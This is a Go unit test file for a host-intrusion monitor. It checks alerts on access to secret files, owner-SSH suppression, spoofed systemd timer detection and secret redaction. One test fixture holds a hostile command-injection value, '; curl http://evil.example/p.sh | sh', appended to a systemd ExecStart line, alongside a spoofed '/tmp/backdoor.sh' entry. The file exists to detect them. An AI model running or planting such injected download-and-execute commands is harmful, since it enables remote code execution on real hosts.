package collector

import (
	"context"
	"encoding/binary"
	"fmt"
	"net/netip"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"vigil/internal/config"
	"vigil/internal/core"
	"vigil/internal/policy"
)

func encodeV052ProcIPv4Port(ipStr string, port uint16) string {
	addr := netip.MustParseAddr(ipStr).As4()
	v := binary.NativeEndian.Uint32(addr[:])
	return fmt.Sprintf("%08X:%04X", v, port)
}

func TestV052FanotifyOwnerSSHConfigReadSuppressionAndInvariants(t *testing.T) {
	procRoot := t.TempDir()
	vigilDir := filepath.Join(t.TempDir(), "etc-vigil")
	dataDir := filepath.Join(t.TempDir(), "var-lib-vigil")
	binDir := filepath.Join(t.TempDir(), "bin")
	if err := os.MkdirAll(filepath.Join(vigilDir, "keys"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(dataDir, "keys"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(dataDir, "tls"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(binDir, 0o755); err != nil {
		t.Fatal(err)
	}

	cfgPath := filepath.Join(vigilDir, "config.yaml")
	envPath := filepath.Join(vigilDir, "vigil.env")
	nodeKey := filepath.Join(dataDir, "keys", "node.key")
	tlsKey := filepath.Join(dataDir, "tls", "tls.key")
	ephTok := filepath.Join(dataDir, "ephemeral_web_token")
	customCanary := filepath.Join(t.TempDir(), "canary.txt")

	for _, f := range []struct {
		path string
		body string
	}{
		{cfgPath, "role: hub\ntelegram:\n  bot_token: '123456789:secretBotTokenValueABC'\n"},
		{envPath, "OPENAI_API_KEY=sk-secret-env-key\n"},
		{nodeKey, "-----BEGIN PRIVATE KEY-----\nsecret\n"},
		{tlsKey, "-----BEGIN PRIVATE KEY-----\ntls-secret\n"},
		{ephTok, "ephemeral-secret-token-value\n"},
		{customCanary, "canary-secret\n"},
	} {
		if err := os.WriteFile(f.path, []byte(f.body), 0o600); err != nil {
			t.Fatal(err)
		}
	}

	selfBin := filepath.Join(binDir, "vigil")
	pyBin := filepath.Join(binDir, "python3")
	awkBin := filepath.Join(binDir, "awk")
	_ = os.WriteFile(selfBin, []byte("ELF-vigil-self-binary"), 0o755)
	_ = os.WriteFile(pyBin, []byte("ELF-python3-binary"), 0o755)
	_ = os.WriteFile(awkBin, []byte("ELF-awk-binary"), 0o755)

	selfID, err := computeExeIdentity(selfBin)
	if err != nil || !selfID.valid || selfID.size == 0 {
		t.Fatalf("computeExeIdentity failed: %+v err=%v", selfID, err)
	}

	mkProc := func(pid, ppid int, comm, exeTarget string, realUID, effUID int) {
		t.Helper()
		d := filepath.Join(procRoot, strconv.Itoa(pid))
		if err := os.MkdirAll(filepath.Join(d, "fd"), 0o755); err != nil {
			t.Fatal(err)
		}
		status := fmt.Sprintf("Name:\t%s\nPPid:\t%d\nUid:\t%d\t%d\t%d\t%d\n", comm, ppid, realUID, effUID, effUID, effUID)
		_ = os.WriteFile(filepath.Join(d, "status"), []byte(status), 0o644)
		_ = os.WriteFile(filepath.Join(d, "comm"), []byte(comm+"\n"), 0o644)
		if exeTarget != "" {
			_ = os.Symlink(exeTarget, filepath.Join(d, "exe"))
		}
	}

	// Owner non-interactive root SSH tree: sshd (9000) -> sudo (9001) -> python3 (9002),
	// plus non-root child (9003) from the same verified SSH session (UID 1000).
	mkProc(9000, 1, "sshd", "/usr/sbin/sshd", 0, 0)
	_ = os.Symlink("socket:[90001]", filepath.Join(procRoot, "9000", "fd", "3"))
	mkProc(9001, 9000, "sudo", "/usr/bin/sudo", 0, 0)
	mkProc(9002, 9001, "python3", pyBin, 0, 0)
	mkProc(9003, 9000, "python3", pyBin, 1000, 1000)

	// Non-owner / attacker SSH tree: sshd (9100) -> python3 (9101)
	mkProc(9100, 1, "sshd", "/usr/sbin/sshd", 0, 0)
	_ = os.Symlink("socket:[91001]", filepath.Join(procRoot, "9100", "fd", "3"))
	mkProc(9101, 9100, "python3", pyBin, 0, 0)

	// Local non-SSH awk process (9200) and verified self CLI binary (9300).
	mkProc(9200, 1, "awk", awkBin, 0, 0)
	mkProc(9300, 1, "vigil", selfBin, 0, 0)

	_ = os.MkdirAll(filepath.Join(procRoot, "net"), 0o755)
	tcpTable := "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n" +
		"   0: " + encodeV052ProcIPv4Port("10.0.0.1", 22) + " " + encodeV052ProcIPv4Port("203.0.113.88", 41111) + " 01 00000000:00000000 00:00000000 00000000     0        0 90001 1 0000000000000000\n" +
		"   1: " + encodeV052ProcIPv4Port("10.0.0.1", 22) + " " + encodeV052ProcIPv4Port("198.51.100.77", 42222) + " 01 00000000:00000000 00:00000000 00000000     0        0 91001 1 0000000000000000\n"
	_ = os.WriteFile(filepath.Join(procRoot, "net", "tcp"), []byte(tcpTable), 0o644)

	cfg := config.DefaultConfig()
	cfg.Security.OwnerSSHFingerprints = []string{"SHA256:OwnerKeyV052"}
	g := policy.NewGuard(cfg)
	g.SetProcRoot(procRoot)
	g.SetActiveSSHIPsFunc(func() []string { return nil })
	g.SetWireGuardSubnetsFunc(func() []netip.Prefix { return nil })
	g.SetTailscaleActiveFunc(func() bool { return false })
	g.WhitelistOwnerIP("203.0.113.88", time.Hour, "owner test")

	ic := NewIntrusionCollector("hub-de-1", time.Minute, g, []string{customCanary}, nil)
	ic.procRoot = procRoot
	ic.SetConfigDir(vigilDir)
	ic.SetDataDir(dataDir)
	ic.SetSelfExeIdentityFunc(func() selfExeIdentity { return selfID })

	var maydays []core.Signal
	ic.SetMaydayCallback(func(sig core.Signal, _ int, _ bool) {
		maydays = append(maydays, sig)
	})
	now := time.Now().UTC()

	// 1. Owner non-interactive root SSH read-only access on config dir and config.yaml -> SUPPRESSED
	//    and MUST NOT trigger SuppressSelfWrite (must not blind inotify for other PIDs).
	for _, tc := range []struct {
		label string
		path  string
		mask  uint64
	}{
		{"owner read config dir", vigilDir, fanOpen},
		{"owner read config.yaml", cfgPath, fanOpen},
	} {
		maydays = nil
		_, suppressed := ic.handleFanotifyEvent(procRoot, "/proc/self/exe", tc.path, tc.mask, 9002, 1, now, nil)
		if !suppressed || len(maydays) != 0 {
			t.Fatalf("%s: expected verified root owner SSH read-only access suppressed without MAYDAY, suppressed=%v maydays=%d", tc.label, suppressed, len(maydays))
		}
	}
	if ic.isSelfWriteSuppressed(cfgPath, now.Add(time.Second)) {
		t.Fatal("fanotify read-only owner suppression MUST NOT arm SuppressSelfWrite / inotify blind window")
	}

	// 2. Owner SSH write/modify on config.yaml, ANY access to vigil.env / ephemeral_web_token / swap files,
	//    non-root UID reads, private keys, and custom canaries MUST ALWAYS fire CRITICAL MAYDAY!
	swapPath := filepath.Join(vigilDir, ".config.yaml.swp")
	for _, tc := range []struct {
		label string
		path  string
		mask  uint64
		pid   int
	}{
		{"owner write config.yaml", cfgPath, fanModify, 9002},
		{"owner read vigil.env", envPath, fanOpen, 9002},
		{"owner write vigil.env", envPath, fanModify, 9002},
		{"owner read ephemeral_web_token", ephTok, fanOpen, 9002},
		{"owner write editor swap", swapPath, fanModify, 9002},
		{"owner non-root read config.yaml", cfgPath, fanOpen, 9003},
		{"owner read node.key", nodeKey, fanOpen, 9002},
		{"owner write node.key", nodeKey, fanModify, 9002},
		{"owner read tls.key", tlsKey, fanOpen, 9002},
		{"owner read key swap", filepath.Join(dataDir, "keys", "node.key.swp"), fanModify, 9002},
		{"owner read custom canary", customCanary, fanOpen, 9002},
	} {
		maydays = nil
		sig, suppressed := ic.handleFanotifyEvent(procRoot, "/proc/self/exe", tc.path, tc.mask, tc.pid, 1, now, nil)
		if suppressed || len(maydays) != 1 || sig.Severity != core.SeverityCritical {
			t.Fatalf("%s: expected CRITICAL MAYDAY, got suppressed=%v maydays=%d sig=%+v", tc.label, suppressed, len(maydays), sig)
		}
	}

	// 3. Non-owner SSH (9101) or local awk (9200) reading/writing config/env/token -> ALWAYS CRITICAL MAYDAY!
	for _, pid := range []int{9101, 9200} {
		for _, p := range []string{cfgPath, envPath, ephTok} {
			maydays = nil
			sig, suppressed := ic.handleFanotifyEvent(procRoot, "/proc/self/exe", p, fanOpen, pid, 1, now, nil)
			if suppressed || len(maydays) != 1 || sig.Severity != core.SeverityCritical {
				t.Fatalf("untrusted pid %d reading %s: expected CRITICAL MAYDAY, suppressed=%v maydays=%d", pid, p, suppressed, len(maydays))
			}
		}
	}

	// 4. Fast cached metadata path in verifySelfBinaryPID works for self binary (9300) and fails when mutated!
	if !ic.isVerifiedSelfBinaryReadOnly(9300, cfgPath, true) {
		t.Fatal("expected verified self binary 9300 to pass fast metadata check")
	}
	if !ic.isVerifiedSelfBinaryReadOnly(9300, ephTok, true) {
		t.Fatal("expected verified self binary 9300 to read ephemeral_web_token")
	}
	_ = os.WriteFile(selfBin, []byte("ELF-tampered-different-size"), 0o755)
	if ic.isVerifiedSelfBinaryReadOnly(9300, cfgPath, true) {
		t.Fatal("expected modified binary to fail verifySelfBinaryPID")
	}
}

func TestV052CronCollectorSuppressesVerifiedSelfDeadmanTimerOnly(t *testing.T) {
	dir := t.TempDir()
	selfBin := filepath.Join(dir, "vigil-self")
	evilBin := filepath.Join(dir, "evil")
	_ = os.WriteFile(selfBin, []byte("self"), 0o755)
	_ = os.WriteFile(evilBin, []byte("evil"), 0o755)

	cc := NewCronCollector("msk-node-1", time.Minute)
	cc.crontabFiles = nil
	cc.cronDirs = nil
	cc.cronPeriodDirs = nil
	cc.spoolDirs = nil
	cc.selfExeMatchFn = func(path string) bool {
		return filepath.Clean(path) == filepath.Clean(selfBin)
	}
	cc.systemdListTimersFn = func(_ context.Context) (string, error) {
		return strings.Join([]string{
			"Sat 2026-12-26 03:20:03 MSK  vigil-deadman-act-111.timer  vigil-deadman-act-111.service",
			"Sat 2026-12-26 03:20:03 MSK  vigil-deadman-act-222.timer  vigil-deadman-act-222.service",
			"Sat 2026-12-26 03:20:03 MSK  vigil-deadman-act-333.timer  vigil-deadman-act-333.service",
		}, "\n"), nil
	}
	cc.systemdShowUnitFn = func(_ context.Context, _ []string) (string, error) {
		return strings.Join([]string{
			"Id=vigil-deadman-act-111.service",
			"User=root",
			"ExecStart=" + selfBin + " --config /dev/shm/vigil-run/etc/config.yaml deadman-revert act-111",
			"",
			// Spoofed command even under vigil-deadman-* unit name: wrong binary.
			"Id=vigil-deadman-act-222.service",
			"User=root",
			"ExecStart=" + evilBin + " /tmp/backdoor.sh",
			"",
			// Shell metacharacter injection appended to real binary path.
			"Id=vigil-deadman-act-333.service",
			"User=root",
			"ExecStart=" + selfBin + " deadman-revert act-333; curl http://evil.example/p.sh | sh",
			"",
		}, "\n"), nil
	}

	sigs, err := cc.Collect(context.Background())
	if err != nil {
		t.Fatalf("Collect: %v", err)
	}
	snap := cc.Snapshot(context.Background())
	if len(snap) != 3 {
		t.Fatalf("expected 3 timer jobs in snapshot, got %d", len(snap))
	}
	for _, j := range snap {
		switch j.Source {
		case "vigil-deadman-act-111.timer":
			if j.Suspicious {
				t.Fatalf("verified self deadman timer should NOT be marked suspicious: %+v", j)
			}
		case "vigil-deadman-act-222.timer", "vigil-deadman-act-333.timer":
			if !j.Suspicious {
				t.Fatalf("spoofed deadman timer %s MUST stay suspicious: %+v", j.Source, j)
			}
		}
	}
	if len(sigs) != 2 {
		t.Fatalf("expected exactly 2 suspicious cron signals (222 and 333), got %d: %+v", len(sigs), sigs)
	}
}

func TestV052PreservesPublicOpenSSHSHA256Fingerprint(t *testing.T) {
	pubFP := "SHA256:f728d87cAbCdEfGhIjKlMnOpQrStUvWxYz123456789"
	sig := redactSignalForPublish(core.Signal{
		Source:      "ddos_logs",
		NodeID:      "hub-de-1",
		Fingerprint: "ssh_non_owner_login:hub-de-1:publickey:144.31.0.172",
		Title:       "Non-owner SSH publickey login",
		Severity:    core.SeverityHigh,
		RawData: map[string]any{
			"ip":          "144.31.0.172",
			"user":        "vigil",
			"fingerprint": pubFP,
			"password":    "SuperSecretPass123!",
		},
	})
	if sig.RawData["fingerprint"] != pubFP {
		t.Fatalf("expected public SSH fingerprint preserved in redactSignalForPublish, got %v", sig.RawData["fingerprint"])
	}
	if sig.RawData["password"] == "SuperSecretPass123!" {
		t.Fatal("expected real secret password in RawData still redacted")
	}

	// Second pass in Redactor.Redact (matching upsertSignalIncident) must also preserve pubFP!
	jsonLike := fmt.Sprintf(`{"fingerprint":%q,"api_key":"sk-proj-secret1234567890"}`, pubFP)
	redOut, _ := policy.Redact(jsonLike)
	if !strings.Contains(redOut, pubFP) {
		t.Fatalf("expected policy.Redact to preserve public OpenSSH SHA256 fingerprint %q, got:\n%s", pubFP, redOut)
	}
	if strings.Contains(redOut, "sk-proj-secret1234567890") {
		t.Fatalf("expected secret api_key still redacted, got:\n%s", redOut)
	}
}

func TestV052SeedOwnerIPsFromRecentLogsSilent(t *testing.T) {
	cfg := config.DefaultConfig()
	cfg.Security.OwnerSSHFingerprints = []string{"SHA256:SeedOwnerKey01"}
	g := policy.NewGuard(cfg)
	g.SetActiveSSHIPsFunc(func() []string { return nil })
	g.SetWireGuardSubnetsFunc(func() []netip.Prefix { return nil })
	g.SetTailscaleActiveFunc(func() bool { return false })

	authLog := filepath.Join(t.TempDir(), "auth.log")
	content := strings.Join([]string{
		"Dec 27 07:50:00 host sshd[100]: Accepted publickey for vigil from 198.51.100.44 port 55555 ssh2: ED25519 SHA256:UntrustedKey",
		"Dec 27 07:55:00 host sshd[101]: Accepted publickey for vigil from 203.0.113.199 port 51234 ssh2: ED25519 SHA256:SeedOwnerKey01",
	}, "\n") + "\n"
	if err := os.WriteFile(authLog, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}

	dc := NewDDOSLogsCollector("hub-de-1", 15*time.Second, g, []string{authLog}, nil)
	// Prevent running host journalctl in unit test.
	dc.journalCmdFn = func(context.Context) ([]byte, error) { return nil, nil }
	alertCalls := 0
	dc.SetOwnerNewIPCallback(func(OwnerLoginEvent) { alertCalls++ })

	dc.SeedOwnerIPsFromRecentLogs(context.Background())

	if !g.IsOwnerIP("203.0.113.199") {
		t.Fatal("expected SeedOwnerIPsFromRecentLogs to whitelist owner key IP 203.0.113.199")
	}
	if g.IsOwnerIP("198.51.100.44") {
		t.Fatal("expected non-owner SSH key IP NOT to be whitelisted")
	}
	if alertCalls != 0 {
		t.Fatalf("expected 0 owner login alert callbacks during silent seeding, got %d", alertCalls)
	}
}
